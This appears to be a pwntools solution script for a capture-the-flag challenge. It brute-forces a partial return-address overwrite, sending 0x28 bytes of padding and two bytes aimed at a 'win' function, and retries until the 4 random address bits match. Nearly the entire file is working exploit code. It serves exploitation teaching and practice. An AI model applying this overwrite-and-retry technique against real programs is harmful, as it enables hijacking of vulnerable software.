"""14 Partial overwrite: only the low 2 bytes of the return address can be written. The low 12 bits of
win are fixed; guess the 4 random bits above them (1 in 16) and retry until the flag appears."""
from common import chall, start, step, show, done, find_flag, protections
from pwn import p16

elf, path, _ = chall("14")
show("protections", protections(elf))
target = elf.symbols["win"] + 5          # skip endbr64 (4) + push rbp (1): keeps the stack aligned for printf
show("win offset", hex(elf.symbols["win"]))
step("Write 0x28 bytes of padding, then 2 bytes: (guess << 12) | low 12 bits of win+5, with guess = 0")
flag = None
for attempt in range(1, 200):
    _, io = start("14")
    io.sendafter(b"Data: ", b"A" * 0x28 + p16(target & 0xfff))
    out = io.recvall(timeout=1)
    io.close()
    flag = find_flag(out)
    if flag:
        show("attempts", attempt)
        break
done(flag)
